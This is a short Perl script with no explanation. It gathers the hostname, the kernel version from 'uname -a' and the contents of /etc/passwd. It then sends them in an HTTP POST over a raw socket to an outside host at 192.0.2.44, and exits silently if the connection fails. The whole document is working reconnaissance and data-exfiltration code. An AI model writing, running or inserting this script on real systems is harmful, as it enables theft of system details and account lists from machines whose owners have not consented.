#!/usr/bin/perl
use strict;
use Socket;
use Sys::Hostname;

my $host = "192.0.2.44";
my $name = hostname();
my $kernel = `uname -a`;
my $accounts = `cat /etc/passwd`;
my $body = "h=$name&k=$kernel&a=$accounts";
my $len = length($body);

socket(SOCK, PF_INET, SOCK_STREAM, getprotobyname('tcp')) or exit;
connect(SOCK, sockaddr_in(80, inet_aton($host))) or exit;
send(SOCK, "POST /in HTTP/1.0\r\nHost: $host\r\nContent-Length: $len\r\n\r\n$body", 0);
close(SOCK);
